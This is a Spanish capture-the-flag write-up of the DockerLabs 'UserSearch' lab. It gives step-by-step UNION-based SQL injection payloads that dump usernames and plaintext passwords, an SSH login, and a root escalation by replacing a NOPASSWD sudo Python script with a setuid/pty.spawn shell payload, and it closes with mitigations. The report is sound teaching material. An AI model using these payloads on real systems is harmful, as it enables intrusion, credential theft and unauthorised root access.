# Reporte de Práctica — UserSearch

**Plataforma:** DockerLabs
**Dificultad:** Medio
**Autor del laboratorio:** kvzlx
**Categoría:** SQL Injection manual (UNION-based) y escalada de privilegios vía `sudo`
**Herramientas utilizadas:** Nmap, Burp Suite, Nano, SSH

---

## 1. Objetivo

Para esta práctica se utiliza el laboratorio **UserSearch**, una aplicación web de búsqueda de usuarios vulnerable a **inyección SQL basada en UNION (UNION-based SQLi)**. El propio laboratorio invita explícitamente a resolverlo de forma **manual**, sin herramientas de automatización, con el fin de reforzar la comprensión de cómo se construye y explota este tipo de ataque paso a paso. El objetivo final es extraer las credenciales almacenadas en la base de datos, acceder por **SSH**, y escalar privilegios abusando de un permiso `sudo` mal configurado sobre un script de Python.

![Ficha del laboratorio UserSearch](../images/UserSearch/01-tarjeta-maquina-usersearch.png)

*Figura 1. Ficha de la práctica "UserSearch" en la plataforma, clasificada con dificultad **Medio** y publicada por kvzlx.*

---

## 2. Despliegue del laboratorio

Se despliega la máquina vulnerable mediante el script de despliegue automático:

```bash
sudo bash auto_deploy.sh usersearch.tar
```

![Despliegue del contenedor UserSearch](../images/UserSearch/02-despliegue-maquina-dockerlabs.png)

*Figura 2. Despliegue del contenedor Docker del laboratorio UserSearch. La herramienta asigna la dirección **172.18.0.2** como IP de la máquina objetivo.*

---

## 3. Reconocimiento (Escaneo de puertos y servicios)

Se realiza un escaneo completo de puertos con Nmap:

```bash
sudo nmap -p- -sS -sC -sV --min-rate 5000 -n -vvv -Pn 172.18.0.2
```

**Desglose de cada parte**

| Parámetro | Función |
|---|---|
| `sudo` | Ejecuta el comando con privilegios de root, necesario para enviar paquetes TCP crudos en el escaneo SYN. |
| `nmap` | Lanza la herramienta de escaneo de red. |
| `-p-` | Escanea todos los puertos TCP (del 1 al 65535), en lugar de solo los ~1,000 más comunes. |
| `-sS` | Realiza un escaneo SYN (*half-open*): envía SYN y, si recibe SYN/ACK, marca el puerto abierto sin completar el *handshake* TCP. |
| `-sC` | Ejecuta los scripts por defecto de NSE (recaba información rápida como banners, títulos HTTP o datos SSL). |
| `-sV` | Sondea los puertos abiertos para identificar el servicio y su versión (por ejemplo, Apache u OpenSSH). |
| `--min-rate 5000` | Indica a Nmap que intente enviar al menos 5,000 paquetes por segundo para acelerar el barrido. |
| `-n` | Desactiva la resolución DNS inversa (PTR), evitando esperas al no traducir IPs a nombres. |
| `-vvv` | Activa el nivel máximo de verbosidad para ver puertos abiertos, cambios de estado y progreso en tiempo real. |
| `-Pn` | Omite el descubrimiento previo por ping/ARP y trata el objetivo como activo. |
| `172.18.0.2` | Dirección IP objetivo (habitual en contenedores Docker en red *bridge*). |

![Resultado del escaneo Nmap](../images/UserSearch/03-resultado-nmap-puertos.png)

*Figura 3. Resultado del escaneo: el puerto **22/tcp** expone **OpenSSH 9.2p1** sobre Debian y el puerto **80/tcp** expone **Apache httpd 2.4.59 (Debian)**, con el título HTTP **"User Search"**.*

---

## 4. Reconocimiento de la aplicación web

Al visitar `http://172.18.0.2/` se encuentra un buscador de usuarios con un único campo de entrada (**Find User**). La propia página incluye una pista significativa:

> *"Avoid tools that automate; you learn more by doing it manually."*

![Página de búsqueda de usuarios](../images/UserSearch/04-pagina-search-users.png)

*Figura 4. Interfaz "Search Users", que invita explícitamente a resolver el laboratorio con técnicas manuales en lugar de herramientas automatizadas como SQLmap.*

Una prueba inicial con una entrada fuera de patrón (una consulta `UNION SELECT` con un número de columnas incorrecto) devuelve un mensaje de la propia aplicación:

![Resultado de consulta no autorizada](../images/UserSearch/05-resultado-unauthorized-query.png)

*Figura 5. Mensaje **"Unauthorized query"**, que confirma que el backend procesa directamente la entrada del usuario dentro de una consulta SQL.*

---

## 5. Fundamentos de la vulnerabilidad: SQL Injection basada en UNION

El backend ejecuta, aproximadamente, una consulta como la siguiente:

```sql
SELECT id, nombre, rol, correo FROM usuarios WHERE nombre = '$INPUT';
```

Al enviar `' pepe UNION SELECT 1,2,3,4 -- -`, la consulta resultante queda así:

```sql
SELECT id, nombre, rol, correo FROM usuarios WHERE nombre = '' pepe UNION SELECT 1,2,3,4 -- -';
```

**Qué hace cada parte del payload**

| Parte | Función | Detalle |
|---|---|---|
| `'` | Cierra la cadena | Rompe la comilla inicial del campo de texto. |
| `pepe` | Valor ficticio / de prueba | En consultas reales suele ir vacío (`' UNION...`) o un texto cualquiera; si la app concatena mal o filtra raro, a veces provoca error o no coincide con ningún registro. |
| `UNION SELECT` | Une dos resultados | Pega el resultado de una segunda consulta al final de la primera. |
| `1,2,3,4` | Columnas de prueba | Indica **4 columnas**; debe coincidir con el número de columnas de la consulta original y tener tipos compatibles. |
| `-- -` | Comenta el resto | Anula la comilla final y cualquier condición posterior para evitar errores de sintaxis. |

**Reglas clave de `UNION SELECT`**

1. **Misma cantidad de columnas:** si la tabla original tiene 3 columnas y se ponen `1,2,3,4`, la base de datos falla.
2. **Tipos compatibles:** en motores estrictos (como PostgreSQL), no siempre basta con `1,2,3,4`; suele usarse `NULL,NULL,NULL,NULL` primero y luego reemplazar por valores o funciones.
3. **Sustitución por datos útiles:** una vez que `1,2,3,4` se ve en pantalla (por ejemplo, si `2` y `3` aparecen reflejados en el HTML), se cambian esos números por `version()`, `database()`, `user()` o nombres de columnas.

### Codificación del payload para su envío por URL

Para probar la inyección en **Burp Suite**, el mismo payload `' pepe UNION SELECT 1,2,3,4 -- -` debe enviarse codificado para viajar correctamente como parte de una URL:

```
pepe'%20UNION%20SELECT%201,2,3%20--%20-
```

Esto se debe a la **codificación URL (*URL encoding* / *percent-encoding*)**, y no a que el motor SQL necesite ver `%20` en su interior. Cuando el payload viaja dentro de una petición HTTP —sobre todo en parámetros `GET` de la URL o en cuerpos `application/x-www-form-urlencoded`—, ciertos caracteres no pueden ir en bruto o cambian su significado en el transporte:

- **Espacio en blanco (` ` → `%20`):** en las URLs no se permiten espacios literales; los navegadores y proxies los convierten a `%20` (o a veces `+` en formularios).
- **Comilla simple (`'`):** en este ejemplo no está codificada, pero en muchos casos también se ve como `%27` si el contexto o filtro lo exige.
- **Qué hace el servidor:** el servidor web / framework decodifica la petición antes de pasar el parámetro a la lógica de la aplicación; ahí el SQL recibe `' pepe UNION SELECT 1,2,3,4 -- -` (o el texto que construya).

---

## 6. Explotación

### 6.1 Determinación del número de columnas

Se intercepta con Burp Suite una petición de prueba al parámetro `user`, enviado por el método **GET**:

```
GET /?user=Hola HTTP/1.1
```

![Petición base interceptada en Burp Suite](../images/UserSearch/06-burpsuite-request-user-hola.png)

*Figura 6. Petición `GET /?user=Hola`, confirmando que el parámetro vulnerable se envía directamente en la URL.*

Se modifica la petición con el payload `UNION SELECT` probando 3 columnas:

```
GET /?user=pepe'%20UNION%20SELECT%201,2,3%20--%20- HTTP/1.1
```

![Respuesta reflejando las columnas 2 y 3](../images/UserSearch/07-burpsuite-union-select-columnas.png)

*Figura 7. La aplicación responde **"Username: 2 - Password: 3"**, confirmando que la consulta acepta exactamente **3 columnas**, y que las columnas 2 y 3 son las que se reflejan en los campos "Username" y "Password" de la plantilla HTML.*

### 6.2 Identificación de la base de datos

Con el número de columnas confirmado, se reemplazan las posiciones reflejadas (2 y 3) por la función `database()`:

```
GET /?user=pepe'%20UNION%20SELECT%201,database(),database()%20--%20- HTTP/1.1
```

![Petición solicitando el nombre de la base de datos](../images/UserSearch/08-burpsuite-request-database.png)

*Figura 8. Petición que sustituye las columnas reflejadas por la función `database()`.*

![Nombre de la base de datos obtenido](../images/UserSearch/09-burpsuite-resultado-nombre-bd.png)

*Figura 9. La aplicación responde **"Username: testdb - Password: testdb"**, revelando que la base de datos activa se llama **`testdb`**.*

### 6.3 Extracción de nombres de usuario

Una vez identificada la base de datos, se construye una consulta que extraiga la información de interés, en este caso los usuarios de la tabla `users`, concatenando todos los resultados en una sola salida mediante `GROUP_CONCAT`:

```
GET /?user=pepe'%20UNION%20SELECT%201,2,group_concat(username)%20from%20users--%20- HTTP/1.1
```

Esta es una extracción **UNION-based** típica de MySQL/MariaDB, asumiendo 3 columnas y una sola columna visible (posición 3): se concatena el contenido de `users.username` en una sola salida mediante `GROUP_CONCAT`. Es importante verificar previamente el conteo exacto de columnas y considerar posibles truncamientos por longitud.

![Consulta con GROUP_CONCAT de nombres de usuario](../images/UserSearch/10-burpsuite-group-concat-usernames.png)

*Figura 10. La respuesta revela los tres nombres de usuario registrados en la base de datos: **`admin`**, **`user1`** y **`kvzlx`**.*

### 6.4 Extracción de contraseñas

Finalmente, se amplía la consulta para que la petición devuelva también las contraseñas asociadas a cada usuario:

```
GET /?user=pepe'%20UNION%20SELECT%201,2,group_concat(username,password)%20from%20users--%20- HTTP/1.1
```

![Petición solicitando usuarios y contraseñas concatenados](../images/UserSearch/11-burpsuite-request-group-concat-passwords.png)

*Figura 11. Petición que concatena `username` y `password` en una sola columna reflejada.*

![Credenciales obtenidas de la base de datos](../images/UserSearch/12-burpsuite-resultado-credenciales.png)

*Figura 12. Resultado final: **`adminadminpassword,user1user1password,kvzlxkvzlxpassword`**, es decir, las credenciales:*

```
admin : adminpassword
user1 : user1password
kvzlx : kvzlxpassword
```

Al probar estas credenciales, se descubre que el usuario **`kvzlx`** tiene acceso habilitado por SSH.

---

## 7. Acceso inicial por SSH

Con las credenciales obtenidas, se inicia sesión directamente por SSH:

```bash
ssh kvzlx@172.18.0.2
```

![Conexión SSH exitosa con el usuario kvzlx](../images/UserSearch/13-conexion-ssh-kvzlx.png)

*Figura 13. Inicio de sesión SSH exitoso como `kvzlx`, aceptando la huella del host y autenticando con la contraseña obtenida de la base de datos.*

---

## 8. Escalada de privilegios

### 8.1 Enumeración de privilegios con `sudo -l`

Una vez dentro, se revisan los privilegios de `sudo` disponibles para el usuario actual:

```bash
sudo -l
```

`sudo -l` lista los comandos y privilegios que el usuario actual tiene permitidos (o prohibidos) ejecutar mediante `sudo`, según la configuración de `/etc/sudoers` y `/etc/sudoers.d/`.

**Qué muestra en la práctica**

- **Comandos autorizados:** rutas exactas de binarios que se pueden correr con `sudo` (por ejemplo, `/usr/bin/systemctl` o `/usr/bin/apt`).
- **Reglas de usuario/contraseña:** si pueden ejecutarse como root o como otro usuario (`(ALL : ALL)`), y si requieren contraseña (`NOPASSWD` indica que no la pide).
- **Variables de entorno:** si hay entradas `env_keep` o `SETENV` habilitadas.

![Resultado de sudo -l](../images/UserSearch/14-resultado-sudo-l.png)

*Figura 14. El usuario `kvzlx` tiene permitido ejecutar, sin contraseña (**`NOPASSWD`**), el comando **`/usr/bin/python3 /home/kvzlx/system_info.py`** como root.*

### 8.2 Abuso del script con permisos NOPASSWD

Se cuenta con permiso para ejecutar y leer el archivo `system_info.py` como root y sin contraseña, además de poder usar la librería estándar de **Python 3**. Se aprovecha este acceso para **reemplazar el archivo original por uno propio**.

Primero, se accede al directorio donde reside el script:

```bash
cd /home/kvzlx/
ls
```

![Listado del directorio home de kvzlx](../images/UserSearch/15-listado-directorio-home-kvzlx.png)

*Figura 15. El directorio contiene el archivo `system_info.py`, objetivo de la sustitución.*

Se elimina el archivo original:

```bash
rm system_info.py
```

El comando `rm system_info.py` elimina el archivo `system_info.py` del directorio actual.

**Desglose pieza por pieza**

| Parte | Función |
|---|---|
| `rm` | Utilidad para borrar archivos (o directorios si se añade `-r`). |
| `system_info.py` | Nombre del archivo objetivo. |

![Eliminación del archivo original](../images/UserSearch/16-eliminacion-system-info-py.png)

*Figura 16. Se confirma la eliminación del archivo protegido contra escritura, tras aceptar la advertencia de `rm`.*

Ahora se crea un nuevo archivo con el mismo nombre, pero con un contenido que permita cambiar el **UID** y el **GID** del proceso a root, para después abrir una shell interactiva:

```bash
nano system_info.py
```

```python
import os
import pty

os.setuid(0)
os.setgid(0)

pty.spawn("/bin/bash")
```

![Código del payload en Python creado con Nano](../images/UserSearch/17-codigo-payload-python-nano.png)

*Figura 17. Contenido del nuevo `system_info.py`: fija el UID y GID efectivos a `0` (root) y genera una shell interactiva de `/bin/bash` mediante `pty.spawn`.*

Se confirma que el archivo malicioso quedó en su lugar, con el mismo nombre que espera la regla de `sudo`:

![Verificación del archivo modificado](../images/UserSearch/18-verificacion-archivo-modificado.png)

*Figura 18. El archivo `system_info.py` ya contiene el nuevo payload, listo para ser invocado mediante la regla `NOPASSWD` de `sudo`.*

Finalmente, se invoca la librería de Python 3 con privilegios de root para ejecutar el archivo modificado:

```bash
sudo /usr/bin/python3 /home/kvzlx/system_info.py
```

![Escalada de privilegios a root](../images/UserSearch/19-escalada-privilegios-root.png)

*Figura 19. Al ejecutarse el script malicioso bajo `sudo`, `whoami` confirma acceso como **root**, completando la escalada de privilegios sobre la máquina.*

---

## 9. Resultado

Se logró comprometer por completo la máquina objetivo siguiendo la siguiente cadena de ataque:

1. **Reconocimiento** con Nmap → SSH (22) y aplicación web Apache (80), titulada "User Search".
2. **Identificación de la vulnerabilidad**: el parámetro `user` (método GET) concatena la entrada directamente en una consulta SQL, sin sanitización ni parametrización.
3. **Determinación manual del número de columnas** (3) mediante `UNION SELECT 1,2,3` y observación de las posiciones reflejadas en la plantilla HTML.
4. **Identificación de la base de datos** (`testdb`) sustituyendo las columnas reflejadas por `database()`.
5. **Extracción de nombres de usuario** (`admin`, `user1`, `kvzlx`) mediante `GROUP_CONCAT(username)`.
6. **Extracción de contraseñas** concatenadas junto a los usuarios mediante `GROUP_CONCAT(username,password)`.
7. **Acceso SSH** con la cuenta `kvzlx`, la única con acceso habilitado entre las credenciales obtenidas.
8. **Enumeración de privilegios** con `sudo -l`, revelando permiso `NOPASSWD` para ejecutar `/usr/bin/python3 /home/kvzlx/system_info.py` como root.
9. **Sustitución del script autorizado** por uno propio que fija `setuid(0)`/`setgid(0)` y genera una shell interactiva.
10. **Escalada de privilegios a root** al invocar `sudo /usr/bin/python3 /home/kvzlx/system_info.py`.

## 10. Conclusión

Esta práctica refuerza, de forma deliberadamente manual, los fundamentos de una **inyección SQL basada en UNION**: determinar el número de columnas, identificar las posiciones reflejadas y sustituirlas progresivamente por funciones del motor de base de datos hasta extraer información sensible, sin depender de herramientas automatizadas como SQLmap. El compromiso se agrava en la fase de post-explotación, donde una regla de **`sudo`** demasiado permisiva —permitir ejecutar un script de Python como root sin contraseña, sin verificar su integridad— permite a un atacante **reemplazar el propio script autorizado** y obtener una shell de root de forma trivial. Como medidas de mitigación se recomienda:

- Utilizar **sentencias preparadas (prepared statements)** o un **ORM** con *binding* de parámetros en todas las consultas SQL que reciban datos de entrada del usuario, evitando la concatenación directa de variables en la consulta.
- Validar y sanear en el servidor todo dato de entrada, rechazando caracteres y patrones típicos de inyección SQL (comillas, palabras clave como `UNION`/`SELECT`, comentarios SQL).
- **No reflejar directamente en el HTML** los valores devueltos por la base de datos sin un contexto claro, ya que esto facilita enormemente mapear qué columna corresponde a qué campo durante un ataque UNION-based.
- Aplicar **hashing robusto** a las contraseñas (bcrypt, scrypt o Argon2) en lugar de almacenarlas en texto plano, de modo que una fuga de la base de datos no exponga credenciales utilizables de forma directa.
- Restringir al mínimo las reglas de **`sudo`**, evitando permisos `NOPASSWD` sobre scripts ubicados en directorios donde el propio usuario autorizado tiene permisos de escritura o eliminación.
- Verificar la **integridad** de los scripts invocados por `sudo` (por ejemplo, mediante sumas de verificación, permisos de solo lectura para el usuario y propietario `root`), de forma que no puedan ser sustituidos por el usuario que los ejecuta.
- Aplicar el principio de **mínimo privilegio**, otorgando acceso SSH y permisos de `sudo` únicamente a las cuentas y comandos estrictamente necesarios.

---

*Reporte elaborado como parte de la práctica "UserSearch" (Medio).*
